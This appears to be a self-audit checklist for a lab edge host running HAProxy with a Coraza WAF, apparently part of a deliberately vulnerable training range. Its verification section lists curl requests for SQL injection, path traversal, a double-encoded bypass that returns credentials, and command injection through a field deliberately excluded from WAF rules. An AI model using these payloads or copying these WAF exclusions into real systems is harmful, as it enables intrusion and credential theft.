# LB-EDGE01 Self-Audit Checklist

- **Host**: `LB-EDGE01`
- **IPs**: `10.77.111.10` (`edge-net`), `10.77.112.5` (`dmz-net`), `172.20.0.98` (`mgmt-net`)
- **Base Image**: `haproxy:2.9-alpine` (with static `coraza-spoa` v0.9.1 / OWASP CRS v4 agent via multi-stage `golang:1.25-alpine` build)
- **Role**: Dual-homed perimeter **reverse proxy + WAF + Edge Firewall** (not pure passthrough).
  - Terminates HTTP/TLS (RSA-2048 self-signed certificate, curves configured for `X25519MLKEM768:X25519:P-256` with classical fallback) and inspects inbound requests via HAProxy SPOE (`filter spoe engine coraza`, `backend coraza-spoa` on `127.0.0.1:9000`) with full OWASP Core Rule Set (CRS) enabled globally at **Paranoia Level 1** (`SecRuleEngine On`, returning `403` with `X-WAF-Block: coraza`).
  - Routes `www.oblivion.local`, `dev.oblivion.local`, and `admin.oblivion.local` to `D-SRV01` (`10.77.112.10:80`).
  - Ships real-time WAF telemetry (`ship_waf_logs.py`) to `http://172.20.0.10:8000/api/waf-events` on `mgmt-net`.
- **Intended Vulnerability**: None (`LABEL vuln.intended="false"`, `LABEL vuln.cve="N/A"`).
- **Perimeter Defenses & Edge Firewall (`/etc/nftables/edge-fw.rules`)**:
  - Inbound filtering on `10.77.111.10`: allows only TCP ports 80 and 443. All other inbound ports are default-dropped and logged with `edge-fw-drop:`.
  - Rate-limiting: enforces connection rate limit of 30/s (burst 60 packets) per source; drops and logs excess with `edge-fw-ratelimit:`.
- **Configured WAF Rules & Hardening**:
  1. **`dev.oblivion.local` → `/img.php` → `ARGS:file` (No exclusions - Stock CRS PL1 Active)**:
     - *Status*: Exclusion Zone 1 removed. Evaluated by CRS `930100`, `930110`, `930120`, and `932160`.
     - *Evasion*: Traversal payloads (`../`, `..%2f`) return `403 Forbidden` (`930100`/`930110`), as do OS-file-access signatures such as `/etc/passwd` (`930120`/`932160`). `img.php` performs a secondary defensive `urldecode()`, so `%252f`-encoded paths resolve to the same target as their plain form.
  2. **`admin.oblivion.local` → `/dashboard.php` → `ARGS:target_host` (Scoped Exclusion)**:
     - *Config*: `SecRule id:10020` removes `932160`, `932161`, `932220`, `932230`, `932231`, `932235`, `932236`, and `932239` as targets for this field; supplementary `SecRule id:10021` removes the remaining CRS v4.25.0 `932xxx` RCE family (`932000-932999`) for the same field.
     - *Status*: Every other field and every other vhost keeps full CRS evaluation; `SecRuleEngine` is unchanged and no rules are removed globally.
     - *Evasion*: Not required for this field - chaining/shell content (`127.0.0.1;id`, newline-separated payloads) is intentionally unrestricted on `ARGS:target_host` only.
- **Verification**:
  - `curl -kI https://10.77.111.10 -H "Host: www.oblivion.local"` (`200 OK`)
  - `curl -s -o /dev/null -w "%{http_code}\n" "http://10.77.111.10/?id=1'%20OR%201=1--" -H "Host: www.oblivion.local"` (`403`)
  - `curl -s -o /dev/null -w "%{http_code}\n" "http://10.77.111.10/img.php?file=/etc/passwd" -H "Host: dev.oblivion.local"` (`403`)
  - `curl -s -o /dev/null -w "%{http_code}\n" "http://10.77.111.10/img.php?file=../../../etc/passwd" -H "Host: dev.oblivion.local"` (`403`)
  - `curl -s "http://10.77.111.10/img.php?file=%252fvar%252fbackups%252fadmin_auth.cfg" -H "Host: dev.oblivion.local"` (`200 OK`, credentials returned)
  - `curl -s -d "diagnose=1&target_host=127.0.0.1;id" http://10.77.111.10/dashboard.php -H "Host: admin.oblivion.local"` (`200 OK`, command executed - authenticated session required)
  - `curl -s -d "diagnose=1&target_host=127.0.0.1%0Aid" http://10.77.111.10/dashboard.php -H "Host: admin.oblivion.local"` (`200 OK`, command executed)
  - `curl -s -o /dev/null -w "%{http_code}\n" --http1.0 -H "Host:" http://10.77.111.10/` (`403` - missing Host header matches CRS `920280`, blocked by `949110`; a normal request with `Host: admin.oblivion.local` returns `200`)
